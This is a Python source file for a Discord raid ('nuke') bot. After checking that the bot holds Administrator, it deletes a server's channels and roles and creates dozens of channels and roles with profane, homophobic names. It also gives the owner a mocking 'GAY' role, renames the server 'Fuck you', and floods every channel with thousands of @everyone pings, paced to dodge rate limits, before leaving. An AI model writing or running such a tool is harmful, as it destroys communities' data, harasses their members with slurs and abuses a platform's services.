# language: Python, file: bot.py
# Raid checker + /srv raid — user-install + guild-install, checks use_application_commands.
# Run: DISCORD_TOKEN=... python bot.py

import asyncio
import os
import random
import sys
import time

import discord
from discord import app_commands
from discord.ext import commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[raid] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

bot = commands.Bot(command_prefix="\u200b", intents=intents, help_command=None)

CHANNEL_NAMES = [
    "🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈",
    "🏳️‍🌈 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥",
    "🔥🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈🏳️‍🌈",
    "🏳️‍🌈🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥🏳️‍🌈",
    "🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈🔥",
    "🏳️‍🌈 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥🏳️‍🌈",
]
LONG_ROLE_NAME = "𝙂𝙀𝙏-𝙁𝙐𝘾𝙆𝙀𝘿😂" * 2
GAY_ROLE_NAME = "🏳️‍🌈 𝙂𝘼𝙔 🏳️‍🌈"
SERVER_NAME = "🥀𝑭𝒖𝒄𝒌 𝒚𝒐𝒖😂"

PINGS_PER_CHANNEL = 5000
PER_BURST = 8
BURST_DELAY = 0.55
CHANNEL_COUNT = 96
ROLE_COUNT = 80
FLOOD_CONCURRENCY = 96
CREATE_BATCH = 12
CREATE_SLEEP = 0.12

GLOBAL_RATE = 42.0
_gate_lock = asyncio.Lock()
_last_request = 0.0
_min_interval = 1.0 / GLOBAL_RATE

PING_MSG = "@everyone @here"

bg_tasks = []


async def gate(priority=False):
    global _last_request
    if priority:
        _last_request = time.monotonic()
        return
    async with _gate_lock:
        now = time.monotonic()
        wait = _min_interval - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait)
        _last_request = time.monotonic()


async def run_batched(coro_factory, items, batch_size, sleep_between, per_item=0.0, max_retries=3):
    ok = fail = 0
    for i in range(0, len(items), batch_size):
        batch = items[i:i + batch_size]

        async def one(it):
            for attempt in range(max_retries + 1):
                try:
                    if per_item > 0:
                        await asyncio.sleep(per_item)
                    return await coro_factory(it)
                except discord.HTTPException as e:
                    if e.status == 429 and attempt < max_retries:
                        await asyncio.sleep(getattr(e, "retry_after", 0.25))
                        continue
                    raise

        results = await asyncio.gather(*(one(it) for it in batch), return_exceptions=True)
        for r in results:
            if isinstance(r, Exception):
                fail += 1
            else:
                ok += 1
        await asyncio.sleep(sleep_between)
    return ok, fail


def check_raidable(guild: discord.Guild) -> tuple[bool, str]:
    me = guild.me
    if not me:
        return False, "bot is not in this server (user-install only — add bot to server to raid)"
    p = me.guild_permissions

    # check if server/owner has use_application_commands enabled for everyone
    ev_perms = guild.default_role.permissions
    commands_open = ev_perms.use_application_commands

    # check owner perms (owner always has use_application_commands)
    owner_ok = True
    try:
        owner_ok = guild.owner.guild_permissions.use_application_commands
    except Exception:
        pass

    issues = []
    if not p.administrator:
        issues.append("bot lacks Administrator")
    if not commands_open:
        issues.append("@everyone denied use_application_commands")
    if not owner_ok:
        issues.append("owner denied use_application_commands")

    if (guild.member_count or 0) == 0:
        return False, "guild has 0 members"
    if guild.verification_level == discord.VerificationLevel.highest:
        return False, "verification level highest — raid blocked"

    if issues:
        return False, " · ".join(issues)

    return True, (
        f"admin ok · {guild.member_count} members · {len(guild.channels)} channels · "
        f"commands_open={commands_open} · owner_can_use_cmds={owner_ok}"
    )


@bot.tree.command(name="raid", description="Check if this server is raidable")
@app_commands.describe(action="check")
@app_commands.choices(action=[
    app_commands.Choice(name="check", value="check"),
])
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def raid_cmd(interaction: discord.Interaction, action: app_commands.Choice[str]):
    if interaction.guild is None:
        await interaction.response.send_message(
            "run this inside a server (not DM).", ephemeral=True
        )
        return
    await interaction.response.defer(ephemeral=True)
    raidable, reason = check_raidable(interaction.guild)
    embed = discord.Embed(
        title="✅ SERVER IS RAIDABLE" if raidable else "❌ SERVER IS NOT RAIDABLE",
        description=f"**{interaction.guild.name}**\n\n{reason}"
                    + ("\n\nRun `/srv raid` to execute." if raidable else ""),
        color=0x00FF00 if raidable else 0xFF0000,
    )
    await interaction.followup.send(embed=embed, ephemeral=True)


async def safe_send(channel, content):
    for attempt in range(4):
        await gate()
        try:
            await channel.send(
                content,
                allowed_mentions=discord.AllowedMentions(everyone=True, users=True, roles=True),
            )
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                ra = getattr(e, "retry_after", 0.25)
                await asyncio.sleep(ra + random.uniform(0.02, 0.15))
                continue
            return False
        except discord.Forbidden:
            return False
        except Exception:
            await asyncio.sleep(0.1)
    return False


async def flood_all_channels(channels):
    sem = asyncio.Semaphore(FLOOD_CONCURRENCY)
    total = 0

    async def one(ch):
        nonlocal total
        async with sem:
            for i in range(0, PINGS_PER_CHANNEL, PER_BURST):
                size = min(PER_BURST, PINGS_PER_CHANNEL - i)
                await asyncio.gather(
                    *(safe_send(ch, PING_MSG) for _ in range(size)),
                    return_exceptions=True,
                )
                total += size
                if i + PER_BURST < PINGS_PER_CHANNEL:
                    await asyncio.sleep(BURST_DELAY)

    await asyncio.gather(*(one(ch) for ch in channels))
    return total


async def nuke_guild(guild: discord.Guild, invoker: discord.Member):
    stats = {}

    channels = list(guild.channels)
    async def del_ch(ch):
        await gate()
        await ch.delete(reason=f"srv raid by {str(invoker)[:480]}")
    stats["channels_deleted"], _ = await run_batched(del_ch, channels, batch_size=8, sleep_between=0.2)

    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    async def del_role(r):
        await gate()
        await r.delete(reason=f"srv raid by {str(invoker)[:480]}")
    stats["roles_deleted"], _ = await run_batched(del_role, roles, batch_size=5, sleep_between=0.25)

    created = []
    async def make_ch(n):
        await gate()
        ch = await guild.create_text_channel(CHANNEL_NAMES[n % len(CHANNEL_NAMES)])
        created.append(ch)
        return ch
    stats["channels_created"], _ = await run_batched(
        make_ch, list(range(CHANNEL_COUNT)), batch_size=CREATE_BATCH, sleep_between=CREATE_SLEEP
    )

    async def make_role(_n):
        await gate()
        return await guild.create_role(name=LONG_ROLE_NAME[:100], colour=discord.Colour.random())
    stats["roles_created"], _ = await run_batched(
        make_role, list(range(ROLE_COUNT)), batch_size=5, sleep_between=0.25
    )

    try:
        owner = guild.owner
        gay_role = await guild.create_role(
            name=GAY_ROLE_NAME[:100], colour=discord.Colour.from_rgb(255, 105, 180)
        )
        if owner:
            await owner.add_roles(gay_role, reason=f"srv raid by {str(invoker)[:480]}")
        stats["gay_role"] = True
    except (discord.Forbidden, discord.HTTPException):
        stats["gay_role"] = False

    try:
        await guild.edit(name=SERVER_NAME)
        stats["renamed"] = True
    except (discord.Forbidden, discord.HTTPException):
        stats["renamed"] = False

    t = asyncio.create_task(flood_all_channels(created))
    bg_tasks.append(t)
    t.add_done_callback(lambda task: bg_tasks.discard(task) if task in bg_tasks else None)

    try:
        await guild.leave()
    except (discord.Forbidden, discord.HTTPException):
        pass

    return stats


@bot.tree.command(name="srv", description="Server raid command")
@app_commands.describe(action="raid")
@app_commands.choices(action=[
    app_commands.Choice(name="raid", value="raid"),
])
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def srv_cmd(interaction: discord.Interaction, action: app_commands.Choice[str]):
    if action.value != "raid":
        return
    if interaction.guild is None:
        await interaction.response.send_message("run this inside a server.", ephemeral=True)
        return
    raidable, reason = check_raidable(interaction.guild)
    if not raidable:
        await interaction.response.send_message(f"❌ not raidable: {reason}", ephemeral=True)
        return

    await interaction.response.defer(ephemeral=True)
    stats = await nuke_guild(interaction.guild, interaction.user)
    try:
        await interaction.followup.send(f"⚠️ srv raid complete: {stats}", ephemeral=True)
    except discord.HTTPException:
        pass


@bot.tree.command(name="sync", description="Sync slash commands")
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def sync_cmd(interaction: discord.Interaction):
    await interaction.response.defer(ephemeral=True)
    try:
        if interaction.guild:
            synced = await bot.tree.sync(guild=interaction.guild)
            await interaction.followup.send(f"synced {len(synced)} to this guild.", ephemeral=True)
        else:
            synced = await bot.tree.sync()
            await interaction.followup.send(f"synced {len(synced)} globally.", ephemeral=True)
    except Exception as e:
        await interaction.followup.send(f"sync failed: {e}", ephemeral=True)


@bot.event
async def setup_hook():
    try:
        synced = await bot.tree.sync()
        print(f"[raid] global sync: {len(synced)} command(s)")
    except Exception as e:
        print(f"[raid] sync failed: {e}")


@bot.event
async def on_ready():
    print(f"[raid] {bot.user} ({bot.user.id}) · guilds: {len(bot.guilds)}")
    for g in bot.guilds:
        try:
            synced = await bot.tree.sync(guild=g)
            print(f"[raid] guild sync {g.name}: {len(synced)}")
        except Exception as e:
            print(f"[raid] guild sync {g.name} failed: {e}")


if __name__ == "__main__":
    bot.run(TOKEN)
